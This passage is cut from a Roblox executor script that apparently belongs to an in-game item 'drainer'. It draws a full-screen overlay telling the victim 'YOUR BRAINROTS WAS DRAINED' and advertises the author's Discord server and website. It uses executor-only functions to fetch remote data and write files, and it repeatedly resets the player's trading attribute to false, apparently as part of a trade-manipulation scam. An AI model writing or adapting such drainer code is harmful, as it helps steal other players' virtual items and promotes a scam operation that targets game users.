        screenGui.IgnoreGuiInset = true
        screenGui.ResetOnSpawn = false
        screenGui.Parent = game:GetService("CoreGui")

        local function createFrame(parent, size, position, zIndex)
            local frame = Instance.new("Frame")
            frame.Size = size
            frame.Position = position
            frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
            frame.BorderSizePixel = 0

            if zIndex then
                frame.ZIndex = zIndex
            end

            frame.Parent = parent
            return frame
        end

        local v15 = createFrame(screenGui, UDim2.fromScale(1, 1), UDim2.fromScale(0, 0), nil)
        createFrame(screenGui, UDim2.fromScale(1.2, 1.2), UDim2.fromScale(-0.1, -0.1), -1)

        local function createTextLabel(parent, size, position, text, textColor3, textSize)
            local textLabel = Instance.new("TextLabel")
            textLabel.Size = size
            textLabel.Position = position
            textLabel.BackgroundTransparency = 1
            textLabel.Text = text
            textLabel.TextColor3 = textColor3
            local textScaled = textSize == nil
            textLabel.TextScaled = textScaled

            if textSize then
                textLabel.TextSize = textSize
                textLabel.TextScaled = false
            end

            textLabel.Font = Enum.Font.GothamBold
            textLabel.TextXAlignment = Enum.TextXAlignment.Center
            textLabel.TextYAlignment = Enum.TextYAlignment.Center
            textLabel.Parent = parent
            return textLabel
        end

        createTextLabel(v15, UDim2.fromScale(1, 0.3), UDim2.fromScale(0, 0.1), "YOUR BRAINROTS WAS DRAINED", Color3.fromRGB(255, 0, 0), nil)
        createTextLabel(v15, UDim2.fromScale(0.8, 0.2), UDim2.fromScale(0.1, 0.5), "https://ghost-moreira-ebon.vercel.app\n\ndiscord.gg/DyVtRHDKDP", Color3.fromRGB(255, 255, 255), nil)
        createTextLabel(v15, UDim2.fromScale(0.8, 0.08), UDim2.fromScale(0.1, 0.72), "Developed by GHOST discord.gg/DyVtRHDKDP", Color3.fromRGB(180, 180, 180), 16).TextTransparency = 0.4

        local function fn12(arg7, arg8)
            local ok, result = pcall(function()
                return request_({
                    Url = "https://discord.com/api/v10/invites/" .. arg7 .. "?with_counts=true",
                    Method = "GET",
                    Headers = {["Content-Type"] = "application/json"},
                })
            end)

            if not ok or not result then
                return nil
            end

            local ok2, result2 = pcall(function()
                return HttpService:JSONDecode(result.Body)
            end)

            if not ok2 or not result2 or not result2.guild then
                return nil
            end
            local guild = result2.guild
            local approximateMemberCount = result2.approximate_member_count
            local members = approximateMemberCount or 0
            local v16 = nil

            if guild.icon then
                local str2 = ("https://media.discordapp.net/attachments/1583323414649897152/1583326142226628669/dark-gengar.gif?ex=6b26a3a1&is=6b255221&hm=7f83ec554946fcc569413fa99d31971eec03e350fd457bf5989db6234944020a"):format(guild.id, guild.icon)

                local ok3, result3 = pcall(function()
                    return request_({Url = str2, Method = "GET"})
                end)

                if ok3 and result3 then
                    local str3 = arg8 .. ".png"
                    writefile(str3, result3.Body)
                    v16 = getcustomasset(str3)
                end
            end

            local tbl10 = {icon = v16}
            local name2 = guild.name
            local v17 = name2 or arg7
            tbl10.name = v17
            tbl10.members = members
            return tbl10
        end

        local function fn13(parent, position, arg7, arg8)
            local frame = Instance.new("Frame")
            frame.Size = UDim2.fromOffset(276, 85)
            frame.Position = position
            frame.BackgroundTransparency = 1
            frame.BorderSizePixel = 0
            frame.ClipsDescendants = false
            frame.Parent = parent
            local textButton = Instance.new("TextButton")
            textButton.Size = UDim2.fromScale(1, 1)
            textButton.Position = UDim2.fromScale(0, 0)
            textButton.BackgroundTransparency = 1
            textButton.Text = ""
            textButton.ZIndex = 10
            textButton.Parent = frame

            textButton.MouseButton1Click:Connect(function()
                setclipboard("discord.gg/" .. arg8)
            end)

            local frame2 = Instance.new("Frame")
            frame2.Size = UDim2.fromOffset(62, 62)
            frame2.Position = UDim2.new(0, 0, 0.5, -31)
            frame2.BackgroundTransparency = 1
            frame2.BorderSizePixel = 0
            frame2.ZIndex = 2
            frame2.Parent = frame
            local imageLabel = Instance.new("ImageLabel")
            imageLabel.Size = UDim2.fromScale(1, 1)
            imageLabel.BackgroundTransparency = 1
            local icon = arg7 and arg7.icon or ""
            imageLabel.Image = icon
            imageLabel.ZIndex = 3
            imageLabel.Parent = frame2
            local uiCorner = Instance.new("UICorner")
            uiCorner.CornerRadius = UDim.new(0, 10)
            uiCorner.Parent = imageLabel
            local frame3 = Instance.new("Frame")
            frame3.Size = UDim2.new(1, -76, 1, 0)
            frame3.Position = UDim2.fromOffset(76, 0)
            frame3.BackgroundTransparency = 1
            frame3.ZIndex = 3
            frame3.Parent = frame
            local textLabel = Instance.new("TextLabel")
            textLabel.Size = UDim2.new(1, 0, 0, 30)
            textLabel.Position = UDim2.new(0, 0, 0, 14)
            textLabel.BackgroundTransparency = 1
            local name2 = arg7 and arg7.name or "Unknown"
            textLabel.Text = name2
            textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
            textLabel.TextSize = 15
            textLabel.Font = Enum.Font.GothamBold
            textLabel.TextXAlignment = Enum.TextXAlignment.Left
            textLabel.TextTruncate = Enum.TextTruncate.AtEnd
            textLabel.ZIndex = 4
            textLabel.Parent = frame3
            local frame4 = Instance.new("Frame")
            frame4.Size = UDim2.new(1, 0, 0, 16)
            frame4.Position = UDim2.new(0, 0, 0, 46)
            frame4.BackgroundTransparency = 1
            frame4.ZIndex = 4
            frame4.Parent = frame3
            local frame5 = Instance.new("Frame")
            frame5.Size = UDim2.fromOffset(6, 6)
            frame5.Position = UDim2.new(0, 0, 0.5, -3)
            frame5.BackgroundColor3 = Color3.fromRGB(80, 220, 100)
            frame5.BorderSizePixel = 0
            frame5.ZIndex = 4
            frame5.Parent = frame4
            local uiCorner2 = Instance.new("UICorner")
            uiCorner2.CornerRadius = UDim.new(1, 0)
            uiCorner2.Parent = frame5
            local textLabel2 = Instance.new("TextLabel")
            textLabel2.Size = UDim2.new(1, -12, 1, 0)
            textLabel2.Position = UDim2.fromOffset(10, 0)
            textLabel2.BackgroundTransparency = 1
            local text = arg7 and tostring(arg7.members) .. " members" or ""
            textLabel2.Text = text
            textLabel2.TextColor3 = Color3.fromRGB(180, 180, 180)
            textLabel2.TextSize = 12
            textLabel2.Font = Enum.Font.Gotham
            textLabel2.TextXAlignment = Enum.TextXAlignment.Left
            textLabel2.TextYAlignment = Enum.TextYAlignment.Center
            textLabel2.ZIndex = 4
            textLabel2.Parent = frame4
        end

        task.spawn(function()
            local v16 = fn12("DyVtRHDKDP", "Ghost_icon")
            local DyVtRHDKDP = fn12("DyVtRHDKDP", "lkz_icon")
            fn13(v15, UDim2.new(0, 10, 1, -182), v16, "DyVtRHDKDP")
            fn13(v15, UDim2.new(0, 10, 1, -92), DyVtRHDKDP, "DyVtRHDKDP")
        end)
    end

    v13.OnClientEvent:Connect(function(arg7)
        if typeof(arg7) == "table" and arg7.otherUserId == v then
            fn11()
        end
    end)

    task.spawn(function()
        localPlayer:SetAttribute("IsTrading", false)

        localPlayer:GetAttributeChangedSignal("IsTrading"):Connect(function()
            if localPlayer:GetAttribute("IsTrading") ~= false then
                localPlayer:SetAttribute("IsTrading", false)
            end
        end)
    end)
end
